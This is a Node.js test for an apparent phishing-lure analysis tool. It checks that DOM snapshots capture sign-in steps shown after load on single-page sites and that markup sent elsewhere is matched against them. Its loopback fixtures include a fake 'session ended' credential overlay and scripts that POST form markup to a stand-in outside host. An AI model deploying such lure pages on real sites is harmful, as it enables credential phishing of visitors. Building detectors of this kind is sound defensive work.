'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// The page as it was in between. A DOM snapshot was taken when a page finished loading and at finish, and nowhere else. A
// single-page site changes what it shows without loading again (history.pushState, or simply replacing its content), so a sign-in
// step shown after the load and gone before the end was in no snapshot: no copy of its markup in the case, and nothing to compare
// with when a script sent that markup away (the comparison used the last snapshot only).
// (What the code did before, found by this test's first run: a stop of loading is reported after an in-page navigation too, so each
// pushState or replaceState took a snapshot named "load", 34 of them for the page below; a step put on the page with no navigation
// got none.)
// Page A (127.0.0.1): a product list; after 2 s it goes to /login with pushState and shows a sign-in form; at 5 s a script sends the
//   form's markup to another site (localhost); at 7 s it goes to /done and the form is gone; then it calls replaceState 30 times in
//   3 s. Expected: a DOM snapshot of the sign-in step (reason in-page-navigation) holding the form; page-markup-sent for the send,
//   matched against that snapshot; the final snapshot without the form; no more than four in-page snapshots in all.
// Page B: no navigation at all; after 2 s a sign-in overlay is put on the page; the visitor types a password; a script then sends
//   the overlay's markup to another site and takes the overlay away. Expected: a DOM snapshot taken when the sensitive field was
//   first typed into (reason sensitive-field-input) holding the overlay and not what was typed; page-markup-sent for the send.
// Loopback only; the password is made up.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const VALUE = 'Fwr.Spa7-Step@Pw4'; const FORM_IN_DOM = '<input id="s1" name="signin1" type="password"'; // as the DOM holds it; the page's inline script holds it as a JSON string, its quotes escaped
const LIST = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10].map((n) => `<li class="product product-${n}"><a class="product-link" href="/p/${n}">Product ${n}</a><span class="price" data-sku="sku-${n}">${n * 7}.50</span></li>`).join('');
const FORM = ['Email address', 'Password', 'Memorable word', 'Phone number', 'Date of birth'].map((l, i) => `<div class="signin-row row-${i}"><label class="signin-label" for="s${i}">${l}</label><input id="s${i}" name="signin${i}" type="${i === 1 ? 'password' : 'text'}" class="signin-control control-lg" data-step="${i}"></div>`).join('');
const PAGE_A = `<!doctype html><html><head><title>Shop</title></head><body><div id="app"><h1 class="shop-title">Shop</h1><ul class="products">${LIST}</ul></div>
<script>
var other = location.protocol + '//localhost:' + location.port; var app = document.getElementById('app');
setTimeout(function () { history.pushState({}, '', '/login'); app.innerHTML = '<form id="login-step" class="signin-form" onsubmit="return false"><h2 class="signin-title">Sign in to continue</h2>' + ${JSON.stringify(FORM)} + '<button type="submit" class="signin-button">Continue</button></form>'; }, 2000);
setTimeout(function () { fetch(other + '/hit/form', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ step: 'login', html: app.innerHTML }) }); }, 5000);
setTimeout(function () { history.pushState({}, '', '/done'); app.innerHTML = '<p class="thanks">Thank' + ' you. You can close this page.</p>'; }, 7000);
setTimeout(function () { var n = 0; var t = setInterval(function () { n += 1; history.replaceState({}, '', '/done?tick=' + n); if (n >= 30) clearInterval(t); }, 100); }, 8500);
</script></body></html>`;
const PAGE_B = `<!doctype html><html><head><title>News</title></head><body><div id="app"><h1 class="news-title">News</h1><ul class="products">${LIST}</ul></div><div id="layer"></div>
<script>
var other = location.protocol + '//localhost:' + location.port; var layer = document.getElementById('layer'); var sent = false;
setTimeout(function () { layer.innerHTML = '<form id="overlay-step" class="signin-form" onsubmit="return false"><h2 class="signin-title">Your session has ended</h2>' + ${JSON.stringify(FORM)} + '<button type="submit" class="signin-button">Continue</button></form>'; document.getElementById('s1').focus();
  document.getElementById('s1').addEventListener('input', function (e) { if (e.target.value.length >= ${VALUE.length} && !sent) { sent = true; setTimeout(function () { fetch(other + '/hit/overlay', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ html: layer.innerHTML }) }); setTimeout(function () { layer.innerHTML = ''; }, 1500); }, 1000); } }); }, 2000);
</script></body></html>`;

function run(PAGE, id, extraEnv) {
  return new Promise((resolve, reject) => {
    const hits = [];
    const srv = http.createServer((q, s) => { if (q.url.startsWith('/hit/')) { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.push(q.url); s.end('ok'); }); return; } s.setHeader('content-type', 'text/html'); s.end(PAGE); });
    srv.listen(0, () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', ...extraEnv };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; }); const timer = setTimeout(() => child.kill(), 240000);
      child.on('exit', (code) => { clearTimeout(timer); srv.close(); resolve({ code, log, hits }); });
      child.on('error', reject);
    });
  });
}
async function load(r, id) {
  assert.equal(r.code, 0, r.log.slice(-1500)); const m = r.log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
  const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
  const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
  const files = fs.readdirSync(path.join(dir, 'artifacts')); const html = (e) => fs.readFileSync(path.join(dir, 'artifacts', files.find((x) => x.startsWith(e.sha256))), 'utf8');
  return { ev, html, hits: r.hits, snaps: ev.filter((e) => e.type === 'dom-snapshot'), markup: ev.filter((e) => e.type === 'page-markup-sent') };
}

(async () => {
  // A: a sign-in step reached with pushState
  const a = await load(await run(PAGE_A, 'spa-steps', { FWR_LURE_LOAD_MS: '13000' }), 'A'); assert.ok(a.hits.includes('/hit/form'), 'A: the page sent the form\'s markup');
  const inPage = a.snaps.filter((e) => e.reason === 'in-page-navigation'); assert.ok(inPage.length >= 2 && inPage.length <= 4, 'A: a snapshot after each step, and not one per replaceState: ' + JSON.stringify(a.snaps.map((e) => e.reason)));
  const step = inPage.find((e) => a.html(e).includes(FORM_IN_DOM)); assert.ok(step, 'A: the sign-in step is in a snapshot'); assert.match(step.page_url, /\/login$/);
  const fin = a.snaps.find((e) => e.reason === 'finish'); assert.ok(fin && !a.html(fin).includes(FORM_IN_DOM) && a.html(fin).includes('Thank you'), 'A: the final snapshot is of the last step');
  const req = a.ev.find((e) => e.type === 'network-request' && String(e.url || '').endsWith('/hit/form')); const sentA = a.markup.filter((e) => e.ref_event_id === req.event_id);
  assert.ok(sentA.length === 1 && sentA[0].snapshot_reason === 'in-page-navigation' && sentA[0].snapshot_artifact_id === step.artifact_id && sentA[0].other_site === true && sentA[0].host === 'localhost', 'A: the markup sent is matched against the snapshot of that step: ' + JSON.stringify(a.markup.map((e) => [e.url, e.snapshot_reason, e.matched_windows])));
  assert.ok(!JSON.stringify(sentA).includes('signin-control'), 'A: the finding holds no markup');
  // B: an overlay with no navigation, typed into
  const b = await load(await run(PAGE_B, 'spa-overlay', { FWR_LURE_LOAD_MS: '3500', FWR_LURE_AFTER_TYPE_MS: '6000', FWR_LURE_TYPE: VALUE, FWR_LURE_TYPE_FIELD: 'password', FWR_LURE_TYPE_KEYS: 'real' }), 'B'); assert.ok(b.hits.includes('/hit/overlay'), 'B: the page sent the overlay\'s markup: ' + b.hits.join(','));
  const typed = b.snaps.filter((e) => e.reason === 'sensitive-field-input'); assert.equal(typed.length, 1, 'B: one snapshot when the sensitive field was first typed into: ' + JSON.stringify(b.snaps.map((e) => e.reason)));
  assert.ok(b.html(typed[0]).includes(FORM_IN_DOM), 'B: it holds the overlay'); assert.ok(b.snaps.every((e) => !b.html(e).includes(VALUE.slice(0, 6))), 'B: no snapshot holds what was typed');
  assert.ok(!b.html(b.snaps.find((e) => e.reason === 'finish')).includes(FORM_IN_DOM), 'B: the overlay was gone at the end');
  const reqB = b.ev.find((e) => e.type === 'network-request' && String(e.url || '').endsWith('/hit/overlay')); const sentB = b.markup.filter((e) => e.ref_event_id === reqB.event_id);
  assert.ok(sentB.length === 1 && sentB[0].snapshot_reason === 'sensitive-field-input' && sentB[0].other_site === true, 'B: the overlay\'s markup sent is matched against that snapshot: ' + JSON.stringify(b.markup.map((e) => [e.url, e.snapshot_reason, e.matched_windows])));
  console.log(JSON.stringify({ ok: true, test: 'DOM snapshots of a page in between (in-page navigation; first input in a sensitive field)', in_page_snapshots: inPage.length, markup_found: sentA.length + sentB.length }));
})().catch((e) => { console.error(e && e.stack || e); process.exit(1); });
